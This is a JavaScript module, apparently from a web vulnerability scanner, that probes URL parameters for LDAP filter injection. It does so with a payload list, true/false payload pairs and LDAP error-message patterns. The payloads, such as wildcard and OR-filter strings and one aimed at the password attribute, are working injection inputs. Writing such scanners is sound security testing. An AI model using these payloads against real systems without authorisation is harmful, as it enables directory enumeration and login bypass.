/**
 * Reticle - LDAP Injection Detection
 * Tests parameters for LDAP filter injection by sending payloads that
 * manipulate LDAP query logic and detecting behavioral differences.
 */

const LDAPInjection = (() => {
  let _running = false;
  let _aborted = false;

  // LDAP injection payloads
  const PAYLOADS = [
    // Basic filter manipulation
    { payload: "*", description: "Wildcard - match all" },
    { payload: ")(|(uid=*", description: "OR filter injection" },
    { payload: ")(uid=*))(|(uid=*", description: "Nested filter break" },
    { payload: "*)(uid=*))(|(uid=*", description: "Wildcard + filter escape" },
    { payload: "admin)(|(password=*", description: "Extract password attribute" },
    { payload: "*)(&", description: "AND filter break" },
    { payload: "*))%00", description: "Null byte termination" },
    { payload: "\\28", description: "Encoded open paren" },
    { payload: "\\29", description: "Encoded close paren" },
    { payload: ")(cn=*", description: "CN wildcard injection" },
    { payload: "*)(objectClass=*", description: "objectClass enumeration" },
    { payload: "admin*", description: "Prefix wildcard" },
    { payload: "*)(|(objectClass=*", description: "OR with objectClass" },
    { payload: "x])(|(uid=*", description: "Bracket + filter injection" },
  ];

  // Tautology vs contradiction pairs for boolean detection
  const BOOLEAN_PAIRS = [
    { truePayload: "*)(uid=*)(|(uid=*", falsePayload: "*)(uid=nonexistent_xyz123" },
    { truePayload: "admin*", falsePayload: "zzz_nonexistent_user_xyz" },
    { truePayload: "*", falsePayload: "x]y[z_impossible_value_123" },
  ];

  // Error indicators suggesting LDAP context
  const ERROR_PATTERNS = [
    /invalid.*filter/i,
    /bad search filter/i,
    /ldap.*error/i,
    /unrecognized.*filter/i,
    /search filter.*invalid/i,
    /javax\.naming/i,
    /LDAPException/i,
    /LDAP_FILTER_ERROR/i,
    /net\.ldap/i,
    /ldap_search/i,
    /invalid dn/i,
    /DSA is unwilling/i,
    /NamingException/i,
  ];

  /**
   * Test a parameter for LDAP injection.
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      parameter: paramName,
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline response
    const baseResp = await fetchResponse(baseUrl);
    if (!baseResp || _aborted) { _running = false; return results; }

    // Test error-based detection
    for (const entry of PAYLOADS) {
      if (_aborted) break;

      const url = new URL(baseUrl);
      url.searchParams.set(paramName, entry.payload);
      const resp = await fetchResponse(url.toString());
      if (!resp) continue;

      const test = {
        payload: entry.payload,
        description: entry.description,
        statusCode: resp.status,
        size: resp.body.length,
        errorDetected: false,
      };

      // Check for LDAP error messages
      for (const pattern of ERROR_PATTERNS) {
        if (pattern.test(resp.body) && !pattern.test(baseResp.body)) {
          test.errorDetected = true;
          results.findings.push({
            severity: "high",
            category: "LDAP Injection",
            title: `LDAP error triggered in parameter: ${paramName}`,
            description: `An LDAP-related error message appeared after injecting LDAP metacharacters.`,
            url: baseUrl,
            evidence: `Payload: ${entry.payload}\nError pattern: ${pattern}\nDescription: ${entry.description}`,
            module: "injection-ldap",
          });
          results.vulnerable = true;
          break;
        }
      }

      // Check for wildcard returning more data (size increase)
      if (entry.payload === "*" && resp.body.length > baseResp.body.length * 1.5) {
        test.wildcardExpansion = true;
        results.findings.push({
          severity: "medium",
          category: "LDAP Injection",
          title: `Wildcard expansion in parameter: ${paramName}`,
          description: `Injecting '*' returned significantly more data, suggesting LDAP wildcard matching.`,
          url: baseUrl,
          evidence: `Baseline size: ${baseResp.body.length}\nWildcard size: ${resp.body.length}\nIncrease: ${Math.round((resp.body.length / baseResp.body.length - 1) * 100)}%`,
          module: "injection-ldap",
        });
        results.vulnerable = true;
      }

      results.tests.push(test);
      await sleep(200);
    }

    // Boolean-based detection
    if (!_aborted) {
      for (const pair of BOOLEAN_PAIRS) {
        if (_aborted) break;

        const trueUrl = new URL(baseUrl);
        trueUrl.searchParams.set(paramName, pair.truePayload);
        const trueResp = await fetchResponse(trueUrl.toString());

        await sleep(200);

        const falseUrl = new URL(baseUrl);
        falseUrl.searchParams.set(paramName, pair.falsePayload);
        const falseResp = await fetchResponse(falseUrl.toString());

        if (!trueResp || !falseResp) continue;

        const sizeDiff = Math.abs(trueResp.body.length - falseResp.body.length);
        const statusDiff = trueResp.status !== falseResp.status;

        if ((sizeDiff > 200 || statusDiff) && trueResp.body !== falseResp.body) {
          results.findings.push({
            severity: "high",
            category: "LDAP Injection",
            title: `Boolean-based LDAP injection in parameter: ${paramName}`,
            description: `True/false LDAP filter conditions produce different responses, indicating filter manipulation.`,
            url: baseUrl,
            evidence: `True payload: ${pair.truePayload} → ${trueResp.status} (${trueResp.body.length}B)\nFalse payload: ${pair.falsePayload} → ${falseResp.status} (${falseResp.body.length}B)\nSize diff: ${sizeDiff}B`,
            module: "injection-ldap",
          });
          results.vulnerable = true;
          break;
        }

        await sleep(200);
      }
    }

    _running = false;
    return results;
  }

  async function fetchResponse(url) {
    try {
      const resp = await fetch(url, { credentials: "include", signal: AbortSignal.timeout(10000) });
      const body = await resp.text();
      return { status: resp.status, body };
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testParameter, isRunning, abort };
})();
